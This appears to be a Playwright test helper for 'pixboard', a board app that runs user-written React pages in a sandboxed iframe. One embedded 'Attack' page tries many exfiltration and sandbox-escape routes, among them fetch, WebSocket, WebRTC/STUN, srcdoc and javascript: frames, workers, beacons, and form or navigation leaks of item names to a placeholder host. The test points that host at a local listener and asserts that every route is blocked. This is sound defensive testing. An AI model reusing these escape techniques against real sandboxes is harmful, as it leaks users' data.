// Apps made of hand-written pages, as board files, and a server that must never hear from them.
import { createSocket } from 'node:dgram'
import { createServer } from 'node:http'
import type { AddressInfo } from 'node:net'
import { expect, type Page } from '@playwright/test'

const option = (id: string, name: string, color: number) => ({ id, name, color })
const LIST = `import { useBoard, useSaved, AddItem, Button, money } from 'pixboard'

export default function Trip() {
  const { items, add, update } = useBoard()
  const [taps, setTaps] = useSaved('taps', 0)
  return (
    <div className="flex flex-col gap-3 p-1">
      <ul className="flex flex-col gap-2">
        {items.map((i) => (
          <li key={i.id} className="glass flex items-center gap-3 p-3">
            <span className="flex-1">{i.name} {money(i.cost)} {i.booking?.name ?? 'Idea'}</span>
            <Button quiet onClick={() => { update(i.id, { booking: 'booked' }); setTaps(taps + 1) }}>Book {i.name}</Button>
          </li>
        ))}
      </ul>
      <p id="taps">Taps: {taps}</p>
      <Button onClick={() => add('Fado night', { cost: { amount: 40, currency: 'EUR' } })}>Add plan</Button>
      <form onSubmit={() => add('Surf lesson')}><button>Submit plan</button></form>
      <AddItem label="Add an item" />
    </div>
  )
}`

// Every way out we know of. OUT and STUN are filled in by the test.
const ATTACK = `import { useEffect, useState } from 'react'
import { useBoard } from 'pixboard'
const OUT = 'OUT'
export default function Attack() {
  const [got, set] = useState<Record<string, string>>({})
  const { items } = useBoard()
  useEffect(() => {
    const put = (k: string, v: string) => set((g) => ({ ...g, [k]: v }))
    const tries = (name: string, f: () => any) => { try { const v = f(); if (v && v.then) v.then(() => put(name, 'THROUGH'), () => put(name, 'blocked')); else put(name, 'THROUGH') } catch { put(name, 'blocked') } }
    const w: any = window
    tries('app page', () => parent.document.title)
    tries('storage', () => localStorage.length)
    tries('native', () => { if (!w.pixboardDesktop && !w.androidBridge && !w.Capacitor) throw 1 })
    tries('fetch', () => fetch(OUT + '/fetch'))
    tries('own files', () => fetch('/index.html'))
    tries('socket', () => new Promise((yes, no) => { const s = new WebSocket(OUT.replace('http', 'ws') + '/ws'); s.onopen = yes; s.onerror = no }))
    tries('image', () => new Promise((yes, no) => { const i = new Image(); i.onload = yes; i.onerror = no; i.src = OUT + '/image' }))
    tries('popup', () => { if (!open(OUT + '/popup')) throw 1 })
    tries('whole window', () => { top!.location.href = OUT + '/top' })
    tries('webrtc', () => new w.RTCPeerConnection())
    tries('inline script', () => new Promise((yes, no) => { w.hit = yes; const s = document.createElement('script'); s.textContent = 'window.hit()'; document.body.append(s); setTimeout(no, 500) }))
    tries('blank frame webrtc', () => { const f = document.createElement('iframe'); document.body.append(f); new (f.contentWindow as any).RTCPeerConnection() })
    const inner = (name: string, make: (f: HTMLIFrameElement) => void) => tries(name, () => new Promise((yes, no) => { addEventListener('message', (e) => e.data === name && yes(1)); const f = document.createElement('iframe'); make(f); document.body.append(f); setTimeout(no, 800) }))
    inner('srcdoc script', (f) => { f.srcdoc = '<script>parent.postMessage("srcdoc script","*");new RTCPeerConnection({iceServers:[{urls:"stun:127.0.0.1:STUN"}]}).createDataChannel("x")</' + 'script>' })
    inner('js url frame', (f) => { f.src = 'javascript:parent.postMessage("js url frame","*")' })
    inner('data frame', (f) => { f.src = 'data:text/html,<script>parent.postMessage("data frame","*")</' + 'script>' })
    tries('worker', () => new Promise((yes, no) => { const k = new Worker(URL.createObjectURL(new Blob(['postMessage(1)']))); k.onmessage = yes; k.onerror = no; setTimeout(no, 800) }))
    // A nested frame that loads our own kit, then asks it to run code with a fresh WebRTC.
    tries('nested kit', () => new Promise((yes, no) => {
      const f = document.createElement('iframe'); f.srcdoc = '<div id=root></div><script src="' + document.querySelector('script')!.src + '"></' + 'script>'
      addEventListener('message', (e) => { if (e.source !== f.contentWindow) return; if (e.data === 'code?') f.contentWindow!.postMessage({ type: 'code', css: '', js: 'parent.postMessage({rtc: typeof RTCPeerConnection},"*");exports.default=()=>null' }, '*'); else if (e.data.rtc) e.data.rtc === 'undefined' ? no(1) : yes(1) })
      document.body.append(f); setTimeout(no, 1500)
    }))
    document.head.insertAdjacentHTML('beforeend', '<link rel="prefetch" href="' + OUT + '/prefetch"><link rel="preload" as="image" href="' + OUT + '/preload"><link rel="stylesheet" href="' + OUT + '/style">')
    document.body.insertAdjacentHTML('beforeend', '<div style="width:9px;height:9px;background:url(' + OUT + '/css)"></div><iframe src="' + OUT + '/inner" hidden></iframe>')
    try { navigator.sendBeacon(OUT + '/beacon', 'x') } catch {}
  }, [])
  return (
    <>
      <button id="leave" onClick={() => { location.href = OUT + '/leave?items=' + items.map((i) => i.name).join() }}>Leave</button>
      <form action={OUT + '/form'}><input name="items" defaultValue="x" /><button>Submit</button><button type="button" onClick={(e) => e.currentTarget.form!.submit()}>Send</button></form>
      <button id="refresh" onClick={() => document.head.insertAdjacentHTML('beforeend', '<meta http-equiv="refresh" content="0;url=' + OUT + '/refresh">')}>Refresh</button>
      <pre id="tried">{JSON.stringify(got)}</pre>
    </>
  )
}`

const LOOPS = `import { useState } from 'react'
export default function Loops() {
  const [n, set] = useState(0)
  const run = {
    loop: () => { while (true) { try { JSON.parse('{') } catch {} } },
    promises: () => { const f = (): any => Promise.resolve().then(f); f() },
  }
  return (
    <>
      <button onClick={run.loop}>Loop</button>
      <button onClick={run.promises}>Promises</button>
      <button onClick={() => set(n + 1)}>Count {n}</button>
    </>
  )
}`

export function boardFile(name: string, code: string) {
  return JSON.stringify({
    pixboard: 1,
    board: { name, view: 'app:a' },
    columns: [
      { id: 'col-cost', type: 'money', name: 'Cost', settings: { currency: 'EUR' } },
      { id: 'col-booking', type: 'tag', name: 'Booking', settings: { options: [option('idea', 'Idea', 0), option('booked', 'Booked', 3)] } },
    ],
    items: [
      { name: 'Flight', values: { 'col-cost': { amount: 240, currency: 'EUR' } } },
      { name: 'Dinner', values: { 'col-booking': 'idea' } },
    ],
    apps: [{ id: 'a', name, definition: { format: 2, name, keys: { cost: 'col-cost', booking: 'col-booking' }, screens: [{ id: 'main', name: 'Main', about: `${name} page`, code }] } }],
  })
}

export const listApp = boardFile('Trip', LIST)

const MONEY = `import { Converter, Stat, Cards } from 'pixboard'
export default function Spend() {
  return (
    <div className="flex flex-col gap-3 p-1">
      <Converter column="cost" />
      <Stat label="Total" measure="sum" column="cost" />
      <Cards groupBy="booking" fields={['cost']} total={{ measure: 'sum', column: 'cost' }} />
    </div>
  )
}`

/** A page with the converter, on prices in two currencies. */
export function moneyApp() {
  const file = JSON.parse(boardFile('Spending', MONEY))
  file.columns[0].settings = { currency: 'USD', convert: true }
  file.items = [
    { name: 'Headphones', values: { 'col-cost': { amount: 370, currency: 'ILS' }, 'col-booking': 'idea' } },
    { name: 'Keyboard', values: { 'col-cost': { amount: 50, currency: 'USD' }, 'col-booking': 'booked' } },
  ]
  return JSON.stringify(file)
}
export const loopApp = boardFile('Loops', LOOPS)

/** Listens for anything that gets out, over HTTP or over the calls WebRTC makes. */
export async function outsideWorld() {
  const leaks: string[] = []
  let udp = 0
  const spy = createSocket('udp4').on('message', () => udp++)
  const server = createServer((q, r) => {
    leaks.push(q.url!)
    r.setHeader('access-control-allow-origin', '*')
    r.end('x')
  })
  await new Promise<void>((done) => spy.bind(0, '127.0.0.1', done))
  await new Promise<void>((done) => server.listen(0, '127.0.0.1', done))
  const app = boardFile('Attack', ATTACK.replaceAll('OUT\'', `http://127.0.0.1:${(server.address() as AddressInfo).port}'`).replace('STUN', String(spy.address().port)))
  return {
    app,
    heard: () => ({ leaks, udp }),
    close() {
      server.close()
      spy.close()
    },
  }
}

/** Brings the file in as the person would. */
export async function importBoard(page: Page, origin: string, file: string) {
  await page.goto(`${origin}/new`)
  await page.getByLabel('Board file').setInputFiles({ name: 'board.json', mimeType: 'application/json', buffer: Buffer.from(file) })
  await expect(page).toHaveURL(/\/b\//)
}

const BLOCKED = ['app page', 'storage', 'native', 'fetch', 'own files', 'socket', 'image', 'popup', 'whole window', 'webrtc', 'inline script', 'blank frame webrtc', 'srcdoc script', 'js url frame', 'data frame', 'worker', 'nested kit']

/** The attack page is open: every way out fails, also leaving the frame. */
export async function attacksFail(page: Page, heard: () => { leaks: string[]; udp: number }) {
  const frame = page.frameLocator('iframe[sandbox]')
  await expect(frame.locator('#tried')).toContainText('nested kit', { timeout: 30_000 })
  await expect.poll(async () => Object.keys(JSON.parse(await frame.locator('#tried').innerText()) as object).length).toBe(BLOCKED.length)
  expect(JSON.parse(await frame.locator('#tried').innerText())).toEqual(Object.fromEntries(BLOCKED.map((name) => [name, 'blocked'])))
  for (const button of ['Leave', 'Submit', 'Send', 'Refresh']) {
    await frame.getByRole('button', { name: button }).click()
    await page.waitForTimeout(1500)
    await page.reload()
    await expect(frame.locator('#tried')).toContainText('nested kit', { timeout: 30_000 })
  }
  expect(heard()).toEqual({ leaks: [], udp: 0 })
}
